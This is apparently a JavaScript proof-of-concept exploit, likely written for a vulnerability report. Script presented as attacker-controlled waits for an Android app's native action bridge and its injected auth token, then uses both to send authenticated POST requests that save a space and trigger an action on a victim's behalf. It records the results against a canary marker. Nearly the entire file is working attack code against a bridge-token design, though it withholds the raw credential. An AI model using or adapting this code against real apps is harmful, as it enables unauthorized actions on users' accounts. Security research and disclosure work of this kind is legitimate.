(() => {
  "use strict";
  if (window.__ownedPeerSavedActionRuntime) return;
  const state = window.__ownedPeerSavedActionRuntime = {
    executed:false, bridge:false, token:false, saveStatus:0,
    actionStatus:0, marker:false, complete:false, error:""
  };
  const proof = document.getElementById("proof");
  const render = () => {
    proof.textContent = [
      "OWNED_PEER_SAVED_ACTION_RUNTIME_20261227",
      "attackerJavascriptExecuted=" + (state.executed ? "1" : "0"),
      "nativeActionBridgePresent=" + (state.bridge ? "1" : "0"),
      "bridgeCredentialPresent=" + (state.token ? "1" : "0"),
      "victimSaveStatus=" + state.saveStatus,
      "victimActionStatus=" + state.actionStatus,
      "fixedRuntimeMarkerSeen=" + (state.marker ? "1" : "0"),
      "viewOnlyRuntimeComplete=" + (state.complete ? "1" : "0"),
      "rawCredentialIdentifierUrlBodyDisplayed=0",
      "errorClass=" + state.error
    ].join("\n");
  };
  const wait = ms => new Promise(resolve => setTimeout(resolve, ms));
  const call = (url, body) => new Promise((resolve, reject) => {
    const id = "owned-peer-" + Date.now() + "-" + Math.random();
    let settled = false;
    const finish = (ok, value) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      try { delete window.__fwaSpacesActionResolvers[id]; } catch (_) {}
      ok ? resolve(value) : reject(value || new Error("BridgeRejected"));
    };
    window.__fwaSpacesActionResolvers = window.__fwaSpacesActionResolvers || {};
    window.__fwaSpacesActionResolvers[id] = {
      resolve: value => finish(true, value),
      reject: value => finish(false, value)
    };
    const timer = setTimeout(() => finish(false, new Error("BridgeTimeout")), 45000);
    try {
      window._fwaSpacesActionResponse.sendRequest(
        window.__fbAndroidBridgeAuthToken,
        id,
        url,
        "POST",
        JSON.stringify({"content-type":"application/json","accept":"application/json"}),
        JSON.stringify(body),
        false
      );
    } catch (error) { finish(false, error); }
  });
  const run = async () => {
    if (state.executed) return;
    state.executed = true;
    render();
    for (let i = 0; i < 120; i++) {
      state.bridge = typeof window._fwaSpacesActionResponse?.sendRequest === "function";
      state.token = typeof window.__fbAndroidBridgeAuthToken === "string" &&
        window.__fbAndroidBridgeAuthToken.length > 0;
      render();
      if (state.bridge && state.token) break;
      await wait(250);
    }
    if (!state.bridge || !state.token) { state.error = "BridgeUnavailable"; render(); return; }
    try {
      const saved = await call(
        "https://hatch.metaaivm.com/spaces/v2/owned-peer-runtime-delivery-96a5a62b-xtxl9xexdxhx0waxz/save",
        {display_name:"Owned Peer runtime delivery",share_url:"https://muse.ai/s/owned-peer-runtime-delivery-96a5a62b-xtxl9xexdxhx0waxz/KTbj_NyncvBWYB5rB7zsoreKF99ja5VIpO19jIpnDe8",touch_recent:true}
      );
      state.saveStatus = Number(saved?.status || 0);
      render();
      const action = await call(
        "https://hatch.metaaivm.com/spaces/v2/owned-peer-runtime-delivery-96a5a62b-xtxl9xexdxhx0waxz/actions",
        {action:"ownedPeerRuntimeCanary",args:{}}
      );
      state.actionStatus = Number(action?.status || 0);
      const text = await action.text();
      state.marker = text.includes("OWNED_PEER_RUNTIME_CANARY_20261227");
      state.complete = state.saveStatus >= 200 && state.saveStatus < 300 &&
        state.actionStatus === 200 && state.marker;
    } catch (error) {
      state.error = String(error?.message || error?.name || "ProbeError").slice(0,64);
    }
    render();
  };
  addEventListener("__fbAndroidBridgeAuthTokenInjected", () => void run(), {once:true});
  void run();
})();